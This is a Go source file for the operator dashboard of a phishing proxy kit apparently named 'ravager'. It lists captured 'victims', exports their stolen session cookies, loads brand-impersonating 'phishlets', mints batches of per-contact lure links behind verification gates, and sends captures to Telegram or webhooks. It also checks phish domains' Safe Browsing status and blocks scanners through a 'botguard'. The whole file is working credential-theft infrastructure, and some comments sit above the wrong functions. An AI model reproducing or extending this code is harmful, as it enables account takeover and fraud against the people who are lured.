// ── dashboard/server.go ──────────────────────────────────────
package dashboard

import (
	"embed"
	"encoding/json"
	"fmt"
	"io"
	"io/fs"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"time"

	"ravager/proxy"
)

//go:embed ui
var uiFS embed.FS

type Server struct {
	store    *proxy.DataStore
	mux      *http.ServeMux
	settings *Settings
	mgr      *proxy.Manager
	lures    *proxy.LureStore
	ui       fs.FS

	tfaMu     sync.Mutex
	tfaCode   string
	tfaExpiry time.Time

	// challenges are the pending two-factor sign-ins, keyed by the opaque
	// token the login page echoes back with the code.
	challenges    map[string]challenge
	challengeCode string
	challengeExp  time.Time

	// generatedPass is the plaintext password minted during this boot, held
	// only so the start-up summary can print it once.
	generatedPass string

	// rep holds the latest Google Safe Browsing verdict per phish host.
	rep        *domainRepStore
	repCheckMu sync.Mutex
}

// Settings is settings.json. The dashboard password is stored as a bcrypt
// hash; DashboardPass is the pre-hash field, still honoured so an existing
// settings.json does not lock its owner out.
type Settings struct {
	TelegramToken string `json:"telegram_token"`
	TelegramChat  string `json:"telegram_chat"`
	DashboardPass string `json:"dashboard_pass"`
	AdminUser     string `json:"admin_user"`
	TwoFactor     bool   `json:"two_factor"`

	// AdminPassHash is the bcrypt hash the login page checks. Written by the
	// setup wizard and by Settings -> Profile.
	AdminPassHash string `json:"admin_pass_hash"`
	// SessionSecret signs the login cookie. Generated once, never shown.
	SessionSecret string `json:"session_secret"`
	// SetupComplete marks a finished first run, so the wizard is not offered
	// again after the operator has changed something it wrote.
	SetupComplete bool `json:"setup_complete"`
	// DashboardDomain is the name the panel is reached on when it differs from
	// the phish domain. Empty means the panel uses the phish domain.
	DashboardDomain string `json:"dashboard_domain"`
	// LoginBgOn paints a blurred picture behind the sign-in card on the phish
	// hosts. LoginBgURL is the picture (any https URL or a data:image URI).
	LoginBgOn  bool   `json:"login_bg_on"`
	LoginBgURL string `json:"login_bg_url"`
}

func NewServer(store *proxy.DataStore, mgr *proxy.Manager, lures *proxy.LureStore) *Server {
	root, err := fs.Sub(uiFS, "ui")
	if err != nil {
		panic(err)
	}

	s := &Server{
		store:    store,
		mux:      http.NewServeMux(),
		settings: loadSettings(),
		mgr:      mgr,
		lures:    lures,
		ui:       root,
		rep:      newDomainRepStore(domainRepPath),
	}

	// The dashboard is never open. A fresh install gets a signed session key, an
	// admin name, and a generated password; an old settings.json with a plaintext
	// password gets it hashed on the way in.
	s.generatedPass = s.ensureAuth()
	if s.settings.TelegramToken != "" {
		store.SetTelegramClient(proxy.NewTelegramClient(s.settings.TelegramToken, s.settings.TelegramChat))
	}
	proxy.SetLoginBackground(s.settings.LoginBgOn, s.settings.LoginBgURL)

	s.mux.HandleFunc("GET /api/victims", s.handleVictims)
	s.mux.HandleFunc("DELETE /api/victims/{id}", s.handleDelete)
	s.mux.HandleFunc("GET /api/victims/{id}/console.txt", s.handleConsoleJS)
	s.mux.HandleFunc("GET /api/victims/{id}/cookies.json", s.handleJSON)
	s.mux.HandleFunc("GET /api/victims/{id}/cookies.txt", s.handleNetscape)
	// A paste or upload lands a new phishlet on disk and registers it.
	s.mux.HandleFunc("POST /api/phishlets", s.handlePhishletCreate)
	s.mux.HandleFunc("POST /api/phishlets/{name}/duplicate", s.handlePhishletDuplicate)
	s.mux.HandleFunc("GET /api/phishlets/{name}/raw", s.handlePhishletRaw)
	s.mux.HandleFunc("DELETE /api/phishlets/{name}", s.handlePhishletDelete)
	s.mux.HandleFunc("GET /api/phishlets", s.handlePhishlets)
	s.mux.HandleFunc("GET /api/domains", s.handleDomains)
	s.mux.HandleFunc("DELETE /api/domains/{domain}", s.handleDomainDelete)
	s.mux.HandleFunc("POST /api/domains/check", s.handleDomainCheck)
	s.mux.HandleFunc("POST /api/domains/cert", s.handleDomainCert)
	s.mux.HandleFunc("GET /api/domains/cert", s.handleDomainCertStatus)
	s.mux.HandleFunc("GET /api/domains/reputation", s.handleDomainRepGet)
	s.mux.HandleFunc("POST /api/domains/reputation", s.handleDomainRepCheck)
	s.mux.HandleFunc("POST /api/victims/delete", s.handleVictimsBulkDelete)
	s.mux.HandleFunc("POST /api/2fa/start", s.handleTwoFactorStart)
	s.mux.HandleFunc("POST /api/2fa/verify", s.handleTwoFactorVerify)
	s.mux.HandleFunc("POST /api/2fa/disable", s.handleTwoFactorDisable)
	s.mux.HandleFunc("POST /api/phishlets/load", s.handlePhishletLoad)
	s.mux.HandleFunc("POST /api/phishlets/reload", s.handlePhishletReload)
	s.mux.HandleFunc("GET /api/config", s.handleConfig)
	s.mux.HandleFunc("POST /api/webhook/test", s.handleWebhookTest)
	s.mux.HandleFunc("GET /api/lures", s.handleLures)
	s.mux.HandleFunc("POST /api/lures", s.handleLureCreate)
	s.mux.HandleFunc("POST /api/lures/batch", s.handleLureBatch)
	s.mux.HandleFunc("DELETE /api/lures/{id}", s.handleLureDelete)
	s.mux.HandleFunc("POST /api/lures/{id}/pause", s.handleLurePause)
	s.mux.HandleFunc("GET /api/overview", s.handleOverview)
	s.mux.HandleFunc("GET /api/logs", s.handleLogs)
	s.mux.HandleFunc("GET /api/notifications", s.handleNotifications)
	s.mux.HandleFunc("POST /api/campaigns/{name}", s.handleCampaignUpdate)
	s.mux.HandleFunc("GET /api/settings", s.handleSettingsGet)
	s.mux.HandleFunc("POST /api/settings", s.handleSettingsPost)
	s.mux.HandleFunc("POST /api/telegram/test", s.handleTelegramTest)
	s.mux.HandleFunc("GET /api/settings/loginbg", s.handleLoginBgGet)
	s.mux.HandleFunc("POST /api/settings/loginbg", s.handleLoginBgUpload)
	s.mux.HandleFunc("DELETE /api/settings/loginbg", s.handleLoginBgClear)
	s.mux.HandleFunc("GET /api/botguard", s.handleBotguardList)
	s.mux.HandleFunc("POST /api/botguard/block", s.handleBotguardBlock)
	s.mux.HandleFunc("POST /api/botguard/clear", s.handleBotguardClearAuto)
	s.mux.HandleFunc("GET /api/botguard/export", s.handleBotguardExport)
	s.mux.HandleFunc("POST /api/botguard/import", s.handleBotguardImport)
	s.mux.HandleFunc("POST /api/botguard/isp", s.handleBotguardISP)
	s.mux.HandleFunc("POST /api/botguard/hosting", s.handleBotguardBlockHosting)
	s.mux.HandleFunc("GET /api/storage", s.handleStorage)

	// ── login gate ──
	s.mux.HandleFunc("GET "+loginPath, s.handleLoginPage)
	s.mux.HandleFunc("GET /logout", s.handleLogout)
	s.mux.HandleFunc("POST /api/logout", s.handleLogout)
	s.mux.HandleFunc("POST /api/login", s.handleLogin)
	s.mux.HandleFunc("POST /api/login/2fa", s.handleLoginTwoFactor)
	s.mux.HandleFunc("GET /api/session", s.handleSession)

	s.mux.Handle("/", http.FileServer(http.FS(root)))

	return s
}

func loadSettings() *Settings {
	s := &Settings{}
	if data, err := os.ReadFile("settings.json"); err == nil {
		json.Unmarshal(data, s)
	}
	return s
}

// auth wraps the mux with the session gate. Empty password is no longer a way
// in: ensureAuth always leaves a hash behind.
func (s *Server) handleVictims(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(s.store.GetVictims())
}

func (s *Server) handleDelete(w http.ResponseWriter, r *http.Request) {
	if !s.store.DeleteVictim(r.PathValue("id")) {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}
	w.WriteHeader(http.StatusOK)
}

func (s *Server) handleConsoleJS(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	data, name, ok := s.store.ConsoleJSNamed(id)
	if !ok {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}
	filename := proxy.SafeName(name) + ".txt"
	if name == id {
		filename = id + ".txt"
	}
	w.Header().Set("Content-Type", "text/plain")
	w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename="%s"`, filename))
	w.Write(data)
}

func (s *Server) handleJSON(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	data, ok := s.store.JSON(id)
	if !ok {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename="%s.json"`, id))
	w.Write(data)
}

func (s *Server) handleNetscape(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	data, ok := s.store.Netscape(id)
	if !ok {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}
	w.Header().Set("Content-Type", "text/plain")
	w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename="%s.cookies.txt"`, id))
	w.Write(data)
}

// phishletRow is one phishlet file plus the campaign state attached to it.
type phishletRow struct {
	File       string   `json:"file"`
	Name       string   `json:"name"`
	Domain     string   `json:"domain"`
	Enabled    bool     `json:"enabled"`
	Loaded     bool     `json:"loaded"`
	Hosts      []string `json:"hosts"`
	HostCount  int      `json:"host_count"`
	Brand      string   `json:"brand"`
	Captures   int      `json:"captures"`
	TLS        bool     `json:"tls"`
	TLSVersion string   `json:"tls_version"`
	Issuer     string   `json:"issuer"`
	Redirect   string   `json:"redirect"`
	// RedirectCustom is false when the landing field is empty and the victim
	// falls back to the phishlet default, which the dashboard shows as an
	// inherited value instead of an empty box.
	RedirectDefault string `json:"redirect_default"`
	RedirectCustom  bool   `json:"redirect_custom"`
}

// hostsFor returns the upstream hosts a phishlet proxies, reading the file when
// the campaign is not currently loaded so an idle phishlet still shows what it
// impersonates.
func (s *Server) phishletFor(name string) *proxy.Phishlet {
	if p := s.mgr.Phishlet(name); p != nil {
		return p
	}
	// LoadPhishletFile merges the template in, so an idle copy still reports
	// the hosts and brand it inherits instead of looking empty.
	p, err := proxy.LoadPhishletFile(filepath.Join(s.mgr.Campaigns().Dir(), name+".json"))
	if err != nil {
		return nil
	}
	return p
}

func (s *Server) hostsFor(name string) []string {
	return phishletHosts(s.phishletFor(name))
}

// brandFor prefers the pin written into the phishlet file and falls back to
// guessing from the name and the upstream hosts.
func (s *Server) brandFor(name string, hosts []string) string {
	if p := s.phishletFor(name); p != nil && p.Brand != "" {
		return p.Brand
	}
	return brandOf(name, hosts)
}

// decorate fills the numbers the Fishlets cards show: how many captures this
// phishlet produced, and what its domain's certificate looks like.
func (s *Server) decorate(row *phishletRow) {
	if row.Domain != "" {
		rep := inspectDomain(row.Domain)
		row.TLS, row.TLSVersion, row.Issuer = rep.TLS, rep.TLSVersion, rep.Issuer
	}
	if p := s.phishletFor(row.Name); p != nil {
		row.RedirectDefault = p.DefaultRedirect()
		row.RedirectCustom = !p.RedirectIsDefault && p.RedirectURL != ""
		if row.Redirect == "" {
			row.Redirect = p.RedirectURL
		}
	}
}

// handlePhishlets lists phishlet files and reports which campaigns are live.
func (s *Server) handlePhishlets(w http.ResponseWriter, r *http.Request) {
	entries, err := os.ReadDir("phishlets")
	if err != nil {
		http.Error(w, "phishlets dir unreadable", http.StatusInternalServerError)
		return
	}
	rows := make([]phishletRow, 0, len(entries))
	seen := make(map[string]bool)

	campaigns := s.mgr.Campaigns().List()
	byName := make(map[string]proxy.Campaign, len(campaigns))
	for _, c := range campaigns {
		byName[c.Name()] = *c
	}
	loaded := make(map[string]bool)
	for _, e := range s.mgr.Set().Engines() {
		loaded[e.Name()] = true
	}

	captures := map[string]int{}
	for _, v := range s.store.GetVictims() {
		captures[v.Phishlet]++
	}

	for _, e := range entries {
		if e.IsDir() || !strings.HasSuffix(strings.ToLower(e.Name()), ".json") {
			continue
		}
		name := strings.TrimSuffix(e.Name(), filepath.Ext(e.Name()))
		c, known := byName[name]
		seen[name] = true
		hosts := s.hostsFor(name)
		row := phishletRow{
			File:      e.Name(),
			Name:      name,
			Domain:    c.Domain,
			Enabled:   known && c.Enabled,
			Loaded:    loaded[name],
			Hosts:     hosts,
			HostCount: len(hosts),
			Brand:     s.brandFor(name, hosts),
			Captures:  captures[name],
		}
		s.decorate(&row)
		rows = append(rows, row)
	}
	// A campaign can outlive its file; surface that instead of hiding it.
	for _, c := range campaigns {
		if seen[c.Name()] {
			continue
		}
		hosts := s.hostsFor(c.Name())
		row := phishletRow{
			Name: c.Name(), Domain: c.Domain, Enabled: c.Enabled, Loaded: loaded[c.Name()],
			Hosts: hosts, HostCount: len(hosts), Brand: s.brandFor(c.Name(), hosts),
			Captures: captures[c.Name()],
		}
		s.decorate(&row)
		rows = append(rows, row)
	}
	sort.Slice(rows, func(i, j int) bool { return rows[i].Name < rows[j].Name })

	names := make([]string, 0, len(rows))
	active := ""
	for _, row := range rows {
		names = append(names, row.File)
		if row.Loaded && active == "" {
			active = row.File
		}
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]any{
		"phishlets": names,
		"rows":      rows,
		"active":    active,
	})
}

// handlePhishletLoad enables a phishlet and rebuilds the engine set.
func (s *Server) handlePhishletLoad(w http.ResponseWriter, r *http.Request) {
	var req struct {
		File   string `json:"file"`
		Domain string `json:"domain"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil || req.File == "" {
		http.Error(w, "invalid request", http.StatusBadRequest)
		return
	}
	if filepath.Base(req.File) != req.File {
		http.Error(w, "file must be a bare filename", http.StatusBadRequest)
		return
	}
	name := strings.TrimSuffix(req.File, filepath.Ext(req.File))
	if err := s.mgr.AddCampaign(name, req.Domain, true); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	w.WriteHeader(http.StatusOK)
	fmt.Fprint(w, "loaded")
}

// primary returns the first loaded phishlet, which is what the single-phishlet
// endpoints report on.
func (s *Server) primary() *proxy.Phishlet {
	if cm := s.mgr.Primary(); cm != nil {
		return cm.Get()
	}
	return nil
}

// primaryName is the phishlet name used when a request does not name one.
func (s *Server) primaryName() string {
	if p := s.primary(); p != nil {
		return p.Name
	}
	return ""
}

// landingFor returns the landing host a lure path hangs off, so each campaign's
// lure URL is built from its own domain.
func (s *Server) landingFor(name string) string {
	p := s.mgr.Phishlet(name)
	if p == nil {
		p = s.primary()
	}
	if p == nil {
		return ""
	}
	for _, h := range p.ProxyHosts {
		if h.IsLanding {
			return h.PhishSub + "." + p.PhishDomain
		}
	}
	if len(p.ProxyHosts) > 0 {
		return p.ProxyHosts[0].PhishSub + "." + p.PhishDomain
	}
	return p.PhishDomain
}

// handleConfig exposes the primary phishlet for the lure generator.
func (s *Server) handleConfig(w http.ResponseWriter, r *http.Request) {
	p := s.primary()
	if p == nil {
		http.Error(w, "no phishlet loaded", http.StatusNotFound)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(p)
}

// handlePhishletReload re-reads every enabled phishlet from disk and rebuilds.
// Edits to capture rules, rewrites, lures and intercepts go live with no
// restart and no dropped listener.
func (s *Server) handlePhishletReload(w http.ResponseWriter, r *http.Request) {
	if s.mgr.Set().Len() == 0 {
		http.Error(w, "no campaign enabled", http.StatusNotFound)
		return
	}
	if err := s.mgr.Reload(); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	w.WriteHeader(http.StatusOK)
	fmt.Fprint(w, "reloaded")
}

// handleWebhookTest posts a synthetic capture to the active phishlet's hook so
// the endpoint can be proven without waiting for a real victim.
func (s *Server) handleWebhookTest(w http.ResponseWriter, r *http.Request) {
	p := s.primary()
	if p == nil {
		http.Error(w, "no phishlet loaded", http.StatusNotFound)
		return
	}
	n := proxy.NewWebhookNotifier(p.Webhook)
	if n == nil {
		http.Error(w, "no webhook configured", http.StatusBadRequest)
		return
	}
	n.Send(&proxy.Victim{
		ID:        "webhook-test",
		Username:  "test@example.com",
		Password:  "hunter2",
		IP:        "203.0.113.7",
		Country:   "Test",
		City:      "Test",
		Phishlet:  p.Name,
		UserAgent: "RAVAGER/webhook-test",
		Custom:    map[string]string{"source": "dashboard"},
	})
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]any{
		"target": n.String(),
		"sent":   true,
	})
}

// handleLures lists lures with the fully-qualified URL for each. A lure belongs
// to one campaign, so its URL is built from that campaign's landing host.
// lureURL is the public link for a lure: subdomain host when it has one,
// otherwise the phishlet's landing host.
func (s *Server) lureURL(l *proxy.Lure) string {
	host := ""
	if l.Sub != "" {
		if c, ok := s.mgr.Campaigns().Get(l.Phishlet); ok && c.Domain != "" {
			host = l.Sub + "." + c.Domain
		}
	}
	if host == "" {
		host = s.landingFor(l.Phishlet)
	}
	if host == "" {
		return l.Path
	}
	return "https://" + host + l.Path
}

// gateLink builds the public link for a lure that carries a verification gate:
// the gate page is opened with the lure id, and the gate redirects to the
// phish host with a one-time token. The host travels as h= so one gate page
// serves every campaign: a new domain needs no edit to the gate HTML.
func gateLink(gate, id, host string) string {
	gate = strings.TrimSpace(gate)
	if gate == "" {
		return ""
	}
	sep := "?"
	if strings.Contains(gate, "?") {
		sep = "&"
	}
	out := gate + sep + "l=" + id
	if host = strings.TrimSpace(host); host != "" {
		out += "&h=" + host
	}
	return out
}

type lureRow struct {
	*proxy.Lure
	URL    string `json:"url"`
	Host   string `json:"host"`
	Domain string `json:"domain"`
}

// domainFor is the phish domain a phishlet answers on: the campaign's bound
// domain when it has one, otherwise the phishlet's own phish_domain. The Lures
// page shows it on every row so a link is never copied to the wrong campaign.
func (s *Server) domainFor(name string) string {
	if c, ok := s.mgr.Campaigns().Get(name); ok && c.Domain != "" {
		return c.Domain
	}
	if p := s.phishletFor(name); p != nil && p.PhishDomain != "" {
		return p.PhishDomain
	}
	if p := s.primary(); p != nil {
		return p.PhishDomain
	}
	return ""
}

// lureRows attaches the public URL and host to each lure. A lure built on a
// subdomain answers on that host, which routes to the campaign through the
// domain suffix match; otherwise it uses the campaign's landing host.
func (s *Server) lureRows(list []*proxy.Lure) []lureRow {
	out := make([]lureRow, 0, len(list))
	for _, l := range list {
		host := ""
		if l.Sub != "" {
			if c, ok := s.mgr.Campaigns().Get(l.Phishlet); ok && c.Domain != "" {
				host = l.Sub + "." + c.Domain
			}
		}
		if host == "" {
			host = s.landingFor(l.Phishlet)
		}
		url := ""
		if host != "" {
			url = "https://" + host + l.Path
		}
		if g := gateLink(l.Gate, l.ID, host); g != "" {
			url = g
		}
		out = append(out, lureRow{Lure: l, URL: url, Host: host, Domain: s.domainFor(l.Phishlet)})
	}
	return out
}

func (s *Server) handleLures(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(s.lureRows(s.lures.List()))
}

// handleLureBatch creates one lure per contact in a single request. Each lure
// gets its own random path so a mailing list never shares a single link.
func (s *Server) handleLureBatch(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Count    int    `json:"count"`
		Phishlet string `json:"phishlet"`
		Sub      string `json:"sub"`
		Note     string `json:"note"`
		Gate     string `json:"gate"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid json", http.StatusBadRequest)
		return
	}
	name := strings.TrimSpace(req.Phishlet)
	if name == "" {
		name = s.primaryName()
	}
	if name == "" {
		http.Error(w, "no phishlet loaded", http.StatusNotFound)
		return
	}
	if s.mgr.Phishlet(name) == nil && s.mgr.Config(name) == nil {
		http.Error(w, "unknown phishlet "+name, http.StatusBadRequest)
		return
	}
	made, err := s.lures.AddBatch(name, req.Sub, req.Note, req.Count)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	if strings.TrimSpace(req.Gate) != "" {
		ids := make([]string, 0, len(made))
		for _, l := range made {
			ids = append(ids, l.ID)
		}
		s.lures.SetGateFor(ids, req.Gate)
		for _, l := range made {
			l.Gate = strings.TrimSpace(req.Gate)
		}
	}
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(s.lureRows(made))
}

func (s *Server) handleLureCreate(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Path     string `json:"path"`
		Note     string `json:"note"`
		Phishlet string `json:"phishlet"`
		Sub      string `json:"sub"`
		Gate     string `json:"gate"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid json", http.StatusBadRequest)
		return
	}
	name := strings.TrimSpace(req.Phishlet)
	if name == "" {
		name = s.primaryName()
	}
	if name == "" {
		http.Error(w, "no phishlet loaded", http.StatusNotFound)
		return
	}
	if s.mgr.Phishlet(name) == nil && s.mgr.Config(name) == nil {
		http.Error(w, "unknown phishlet "+name, http.StatusBadRequest)
		return
	}
	l, err := s.lures.AddWithSub(name, req.Sub, req.Path, req.Note)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	if strings.TrimSpace(req.Gate) != "" {
		s.lures.SetGate(l.ID, req.Gate)
		l.Gate = strings.TrimSpace(req.Gate)
	}
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(s.lureRows([]*proxy.Lure{l})[0])
}

func (s *Server) handleLureDelete(w http.ResponseWriter, r *http.Request) {
	if !s.lures.Delete(r.PathValue("id")) {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}
	w.WriteHeader(http.StatusOK)
}

// handleLurePause pauses a lure for a Go duration; "0" clears the pause.
func (s *Server) handleLurePause(w http.ResponseWriter, r *http.Request) {
	var req struct {
		For string `json:"for"`
	}
	json.NewDecoder(r.Body).Decode(&req)
	d, err := time.ParseDuration(req.For)
	if err != nil {
		http.Error(w, "invalid duration", http.StatusBadRequest)
		return
	}
	if !s.lures.Pause(r.PathValue("id"), d) {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}
	w.WriteHeader(http.StatusOK)
}

// settingsView is settings.json with the secrets stripped. The UI edits names
// and toggles; it never sees the bcrypt hash or the session signing key.
type settingsView struct {
	TelegramToken string `json:"telegram_token"`
	TelegramChat  string `json:"telegram_chat"`
	AdminUser     string `json:"admin_user"`
	TwoFactor     bool   `json:"two_factor"`
	SetupComplete bool   `json:"setup_complete"`
	// PasswordSet says a password exists without saying what it is.
	PasswordSet bool `json:"password_set"`
	// LoginBgOn / LoginBgURL are the sign-in page background choice.
	LoginBgOn  bool   `json:"login_bg_on"`
	LoginBgURL string `json:"login_bg_url"`
}

func (s *Server) view() settingsView {
	return settingsView{
		TelegramToken: s.settings.TelegramToken,
		TelegramChat:  s.settings.TelegramChat,
		AdminUser:     s.settings.AdminUser,
		TwoFactor:     s.settings.TwoFactor,
		SetupComplete: s.settings.SetupComplete,
		PasswordSet:   s.settings.AdminPassHash != "" || s.settings.DashboardPass != "",
		LoginBgOn:     s.settings.LoginBgOn,
		LoginBgURL:    s.settings.LoginBgURL,
	}
}

func (s *Server) handleSettingsGet(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(s.view())
}

// handleSettingsPost merges a partial settings update. The dashboard edits one
// section at a time, so anything it does not send keeps its current value.
func (s *Server) handleSettingsPost(w http.ResponseWriter, r *http.Request) {
	var req struct {
		TelegramToken *string `json:"telegram_token"`
		TelegramChat  *string `json:"telegram_chat"`
		DashboardPass *string `json:"dashboard_pass"`
		AdminPass     *string `json:"admin_pass"`
		TwoFactor     *bool   `json:"two_factor"`
		LoginBgOn     *bool   `json:"login_bg_on"`
		LoginBgURL    *string `json:"login_bg_url"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid json: "+err.Error(), http.StatusBadRequest)
		return
	}
	if req.TelegramToken != nil {
		s.settings.TelegramToken = *req.TelegramToken
	}
	if req.TelegramChat != nil {
		s.settings.TelegramChat = *req.TelegramChat
	}
	// admin_user is deliberately not accepted here: the login name is minted
	// from the name pools and nothing, not even the operator, can change it.
	if req.TwoFactor != nil {
		s.settings.TwoFactor = *req.TwoFactor
	}
	if req.LoginBgOn != nil {
		s.settings.LoginBgOn = *req.LoginBgOn
	}
	if req.LoginBgURL != nil {
		s.settings.LoginBgURL = strings.TrimSpace(*req.LoginBgURL)
	}
	if err := s.persistSettings(); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	// Both spellings are accepted so an older dashboard build keeps working.
	if pass := firstNonEmpty(req.AdminPass, req.DashboardPass); pass != "" {
		if err := s.SetPassword(pass); err != nil {
			http.Error(w, err.Error(), http.StatusInternalServerError)
			return
		}
	}
	// A password change rotates the session key. Re-issue the cookie for the
	// operator making the change so the browser they are on stays signed in.
	if req.AdminPass != nil || req.DashboardPass != nil {
		s.setSession(w, r, s.AdminName())
	}
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(s.view())
}

// normalizeUsername trims and lower-cases a dashboard login name. The login
// check is case-insensitive, so storing it folded keeps the stored value and
// what the operator types on a phone keyboard in agreement.
func normalizeUsername(u string) string {
	return strings.ToLower(strings.TrimSpace(u))
}

func firstNonEmpty(values ...*string) string {
	for _, v := range values {
		if v != nil && *v != "" {
			return *v
		}
	}
	return ""
}

func (s *Server) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	// API responses are live state. Without this the browser caches a GET and
	// keeps serving the pre-delete list until a hard reload.
	if strings.HasPrefix(r.URL.Path, "/api/") {
		w.Header().Set("Cache-Control", "no-store")
	}
	// The panel is never meant to be indexed. A crawler that finds it only
	// needs to stay out of search results.
	w.Header().Set("X-Robots-Tag", "noindex, nofollow")
	if r.URL.Path == "/robots.txt" {
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		io.WriteString(w, "User-agent: *\nDisallow: /\n")
		return
	}
	s.auth(s.mux).ServeHTTP(w, r)
}

// DashboardHost is the hostname the panel is served on when it differs from
// the phish domain. Empty means the panel is only on its own listener.
func (s *Server) DashboardHost() string {
	return strings.ToLower(strings.TrimSpace(s.settings.DashboardDomain))
}
